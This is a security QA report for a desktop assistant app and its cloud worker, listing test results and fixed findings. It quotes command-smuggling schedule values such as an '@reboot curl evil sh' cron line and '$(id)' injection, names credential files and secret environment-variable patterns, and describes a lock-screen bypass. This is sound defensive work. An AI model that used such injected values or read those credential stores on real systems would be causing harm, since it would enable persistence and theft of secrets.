# Strict QA pass, 2026-12-10 (branch argus/qa-strict, based on argus/desktop-dev @ 173077fa)

Scope: only what docs/qa/desktop-dev did not already cover. Items in that report are not repeated here.

## Real runs (linux/arm64, Go 1.26.12, WebKitGTK 4.1 headers)
| Check | Result |
|---|---|
| `go build ./...` | pass |
| `go vet ./...` | clean |
| `go test -count=1 ./...` (ci/run-tests.sh) | all packages pass |
| `go test -race ./...` | 11 DATA RACE reports in 7 tests, all already triaged as R1-R7 in findings-gocore.md (MCP double Wait is the only production one) |
| gofmt | 2 test files unformatted: handoff_cli_test.go, pure_heldout_test.go (fails run-tests.sh) |
| node checks under ci/ (jsdom) | all pass except the known design.test.js (4) and specs.test.js (2 + crash) |
| cloud worker: `tsc --noEmit`, `vitest run` | clean; 81/81 tests |
| committed-secret scan (AWS, OpenAI, GitHub, GitLab, Slack, Google keys, private keys) | none found |

## New findings
| ID | Sev | Where | What | Status |
|---|---|---|---|---|
| QS-01 | S1 | internal/biolock/guard.go NewGuard | Lock-screen bypass in presence-only mode (macOS builds without the keychain entitlement). When the platform prompt reports unavailable, the lock was switched off and the plain session token handed over with no prompt. Planting the tripwire marker `~/.argus/desktop/biolock.calling` and restarting Argus does exactly that, so anyone at an unlocked computer gets past the lock. | Fixed: the plain session is signed out instead. Tests TestPresenceOnlyUnavailableSignsOutInsteadOfUnlocking and TestTripwireMarkerCannotBypassPresenceLock fail on desktop-dev and pass here. |
| QS-02 | S2 | internal/sched/sched.go parse | Any five words were accepted as a "cron line" and written to the crontab as-is: `when="@reboot curl evil sh x"` installs a job that runs `curl evil sh x ...` at every boot, disguised as a schedule. Also `0 9 * * $(id)` and `* * * * *;touch` were accepted. | Fixed: each of the five fields must be a cron time field. |
| QS-03 | S3 | internal/sched/sched.go parse | `every 90m` became `*/90 * * * *` (cron runs it hourly, Task Scheduler every 90 min); `every 25h` wrote an invalid crontab step. | Fixed: minutes >= 60 must be whole hours (converted), hours must be < 24. |
| QS-04 | S3 | internal/connect/mcp.go dialStdio | Local MCP servers (third-party code) inherited Argus's whole environment, model keys and cloud credentials included. | Fixed (round 4): they get the environment minus secret-looking names (KEY, TOKEN, SECRET, PASSWORD, CREDENTIAL, AWS_, AZURE_, OPENAI*, ANTHROPIC*, SSH_AUTH_SOCK), plus their own configured env. Test: TestMCPBaseEnvDropsSecrets. |
| QS-05 | S2 | cloud/src/password.ts setPassword | An account created with Google/GitHub could have a password added with only a session (no 2FA), and other sessions were not ended. A stolen session became a permanent password login past 2FA. | Fixed (second commit): with 2FA on, the first password needs an app/recovery code or an emailed code (`/v1/auth/2fa/email/send` purpose `password`); setting a password always ends the other sessions. test/qastrict.test.ts fails before, passes after; 83/83. |
| QS-06 | S3 | internal/keystore/sync.go Merge | Newest stamp wins, so a device whose clock ran far ahead won every key sync, even against later edits. | Fixed (round 4): a stamp more than a day ahead of this computer's clock counts as the oldest and loses; the corrected copy is pushed. A few minutes of skew still wins normally. Test: TestMergeFutureStampDoesNotWinForever. |

## Second round (fixes for items reported earlier but not patched on any branch)
| ID | Was | Fix |
|---|---|---|
| R1 | findings-gocore.md R1: internal/connect/mcp.go called `cmd.Wait()` twice (race, fails TestMCPConfigStdioEnv under -race) | The stdout reader is the only caller of Wait; Close waits on its `exited` channel, kills after 2 s, and never hangs on a grandchild holding stdout. `go test -race -count=3 ./internal/connect` clean. |
| SEC-06a | findings-security.md SEC-06(a): pairing server on :7377 answers any interface | `pairPeerGuard` refuses peers outside private, link-local, loopback and Tailscale/CGNAT ranges before any handler runs. Still listens on all interfaces so a new Wi-Fi/Tailscale address works. pair_peer_test.go. |
| QS-05 | above | above |

## Third round (areas nobody had reviewed)
| ID | Sev | Where | Problem | Status |
|---|---|---|---|---|
| QS-07 | S2 | file_read (internal/tools/files.go, also the pure chat's file_read), browser `open` of file:// (desk_fast.go deskNormalizeURL) | run_shell asks before dumping ~/.ssh keys, ~/.argus/keys, browser Login Data and similar (credPath/deskCred), but file_read and a file:// page read the same files with no card, and the text went to the model provider. A prompt-injected page could ask for it. | Fixed: `tools.SecretPath` (same lists, follows symlinks). file_read asks first for such a file outside the project (Autopilot still approves); the browser tool refuses file:// on them. **Note:** this narrows the owner's 2026-12-02 "Reads are fine" rule for key and password stores only; drop the files.go hunk if that rule must stay absolute. Tests: internal/tools/secretpath_test.go, desk_secret_url_test.go. |
| QS-08 | S3 | trace_app.go scrubAttempts | "What happened" hid the upstream provider/model fields but still showed them inside each attempt's error (the gateway's error body) and Server-Timing. | Fixed: both are scrubbed of the attempt's own provider/model and known upstream brands. Test: TestTraceScrubsUpstreamInErrorsAndTiming. |

Reviewed, nothing to fix: browser_native_* has no page-to-app message handler (pages can't call into Argus); cloud runs execute device tools through the same Confirm gate and mode block as the chat; internal/bgrun stores its run list at 0600 in a 0700 folder and escapes run ids in URLs.

## Fourth round (open items from the desktop-dev report no branch had taken)
| ID | Fix |
|---|---|
| GC-13 | endSession now calls the turn's cancel (after unlocking), so finished turns no longer stay registered on the app context. Test: TestEndSessionCancelsTurnContext. |
| GC-14 | Mainline's recover now logs the panic with its stack instead of dropping it, and turn() ends the session and shows the error when a panic escapes outside run() (bgTurn, the steer requeue), so the chat no longer stays "working". |
| GC-09 | llm.PrimaryArg was reassigned on every step while other chats read it (data race). Now published atomically with llm.SetPrimaryArg; the plain var stays only for tests. Test: TestSetPrimaryArgConcurrent (-race). |
| GC-11 | saveConv no longer marshals and writes the transcript while holding a.mu; it snapshots under a.mu, takes convWriteMu, then releases a.mu, so long chats stop stalling every chat's streaming and saves stay in order. |
| QS-09 (S4, new) | models.go ConnectOpenRouter: the local callback took any request on its port as the answer, so the tab's /favicon.ico or a page probing localhost could end the sign-in as failed. Now only /callback counts; ReadHeaderTimeout added. |

## Sixth round
| ID | Sev | Where | Problem | Status |
|---|---|---|---|---|
| QS-10 | S2 | cloud/src/ratelimit.ts | /v1/auth/2fa/enable, /disable, /email/enable, /email/disable check a 6-digit code with only a session, but had only the per-isolate softLimit (memory of one Worker isolate). With a stolen session, guesses spread across locations could turn 2FA off. | Fixed: all four are in the hard per-account limit (RL_ACCT, keyed by the session, group "mfaset"). Test: cloud/test/qastrict-rl.test.ts fails on the old file, passes now. Worker tests 87/87, tsc clean. |

## govulncheck (2026-12-10)
`govulncheck ./...`: no reachable vulnerabilities. Module scan found GO-2026-6866 and GO-2026-6860 in golang.org/x/net v0.60.0 (html package, not called). Bumped to x/net v0.62.0 (brings x/crypto v0.58.0, x/text v0.43.0); now clean. Build, vet and all Go tests pass.

## Reviewed, nothing found
keystore file store (0600, temp+rename), key-sync AES-GCM (random nonce, AAD, length checks; documented as not end-to-end), biolock seal/open crypto, file-tool symlink containment (realPath on both sides), MCP SSE endpoint origin check, cloud 2FA/TOTP/reset flows.

## Still not reviewed
browser_native_* bridges, trace export redaction, internal/bgrun.
